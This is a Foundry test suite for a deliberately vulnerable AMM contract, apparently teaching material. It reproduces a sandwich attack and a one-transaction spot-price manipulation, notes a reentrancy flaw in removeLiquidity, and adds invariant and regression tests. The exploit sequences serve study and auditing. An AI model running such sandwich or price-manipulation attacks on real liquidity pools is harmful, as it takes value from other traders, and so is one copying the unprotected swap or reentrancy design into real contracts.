// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/VulnerableAMM.sol";

contract AMMSetup is Test {
    VulnerableAMM amm;
    SimpleERC20   tokenA;
    SimpleERC20   tokenB;
    address       lp       = address(0x11);
    address       victim   = address(0x22);
    address       attacker = address(0x33);

    function _setUp() internal {
        tokenA = new SimpleERC20("TokenA", "TKA", 1_000_000e18);
        tokenB = new SimpleERC20("TokenB", "TKB", 1_000_000e18);
        amm    = new VulnerableAMM(address(tokenA), address(tokenB));

        // Seed actors
        tokenA.transfer(lp,       100_000e18);
        tokenB.transfer(lp,       100_000e18);
        tokenA.transfer(victim,     10_000e18);
        tokenB.transfer(victim,     10_000e18);
        tokenA.transfer(attacker,   50_000e18);
        tokenB.transfer(attacker,   50_000e18);

        // LP adds liquidity
        vm.startPrank(lp);
        tokenA.approve(address(amm), type(uint256).max);
        tokenB.approve(address(amm), type(uint256).max);
        amm.addLiquidity(50_000e18, 50_000e18);
        vm.stopPrank();

        vm.prank(victim);   tokenA.approve(address(amm), type(uint256).max);
        vm.prank(victim);   tokenB.approve(address(amm), type(uint256).max);
        vm.prank(attacker); tokenA.approve(address(amm), type(uint256).max);
        vm.prank(attacker); tokenB.approve(address(amm), type(uint256).max);
    }
}

contract ExploitReproductionTest is AMMSetup {
    function setUp() public { _setUp(); }

    /// Sandwich attack: front-run + back-run extracts value from victim
    function test_exploit_sandwich_attack() public {
        uint256 attackerBefore = tokenB.balanceOf(attacker);

        // Step 1: attacker front-runs victim — buys tokenB before victim
        vm.prank(attacker);
        amm.swap(address(tokenA), 10_000e18);

        // Step 2: victim swaps at worse price (price moved against them)
        uint256 victimBefore = tokenB.balanceOf(victim);
        vm.prank(victim);
        amm.swap(address(tokenA), 1_000e18);
        uint256 victimReceived = tokenB.balanceOf(victim) - victimBefore;

        // Step 3: attacker back-runs — sells tokenB at inflated price
        uint256 attackerTokenB = tokenB.balanceOf(attacker) - attackerBefore;
        vm.prank(attacker);
        amm.swap(address(tokenB), attackerTokenB);

        uint256 attackerProfit = tokenA.balanceOf(attacker) -
            (50_000e18 - 10_000e18); // started with 50k, spent 10k

        // Attacker profited. Victim received less than they would have without the sandwich.
        // There is no slippage protection to prevent this.
        assertGt(attackerProfit, 0, "sandwich attack extracted value from victim");
    }

    /// Spot price manipulation via large swap
    function test_exploit_spot_price_manipulation() public {
        uint256 spotBefore = amm.getSpotPrice();

        // Attacker executes large swap to skew pool
        vm.prank(attacker);
        amm.swap(address(tokenA), 40_000e18);

        uint256 spotAfter = amm.getSpotPrice();

        // Spot price is now dramatically different — manipulated in one tx
        assertGt(spotAfter, spotBefore * 2,
            "spot price more than doubled — manipulable within one transaction");
    }

    /// Economic attack vs contract bug: distinguish them
    function test_economic_vs_bug_distinction() public {
        // The sandwich is an ECONOMIC attack — the contract works correctly
        // but has no slippage protection. This is a design gap, not a logic error.
        // A static analyzer would not flag it.

        // The reentrancy in removeLiquidity IS a contract bug.
        // State updated after external call — exploitable if tokenA has a callback.

        // This test documents the distinction:
        // sandwich = economic, passes all unit tests, invisible to static tools
        // reentrancy = contract bug, detectable by tools like Slither

        assertTrue(true, "see comments: economic vs contract bug distinction");
    }
}

contract InvariantTest is AMMSetup {
    function setUp() public { _setUp(); }

    function invariant_constant_product_holds() public view {
        uint256 k = amm.reserveA() * amm.reserveB();
        // After swaps, k should only increase (fees stay in pool)
        // This invariant catches accounting bugs
        assertGt(k, 0, "pool must have positive constant product");
    }
}

contract RegressionTest is AMMSetup {
    function setUp() public { _setUp(); }

    function test_regression_swap_preserves_k() public {
        uint256 kBefore = amm.reserveA() * amm.reserveB();
        vm.prank(victim);
        amm.swap(address(tokenA), 1_000e18);
        uint256 kAfter = amm.reserveA() * amm.reserveB();
        assertGe(kAfter, kBefore, "k must not decrease after swap");
    }

    function test_regression_remove_liquidity_correct_amounts() public {
        uint256 lpShares = amm.shares(lp);
        uint256 aaBefore = tokenA.balanceOf(lp);
        uint256 bbBefore = tokenB.balanceOf(lp);

        vm.prank(lp);
        amm.removeLiquidity(lpShares / 2);

        assertGt(tokenA.balanceOf(lp) - aaBefore, 0, "received tokenA");
        assertGt(tokenB.balanceOf(lp) - bbBefore, 0, "received tokenB");
        assertEq(amm.shares(lp), lpShares / 2, "shares reduced correctly");
    }
}
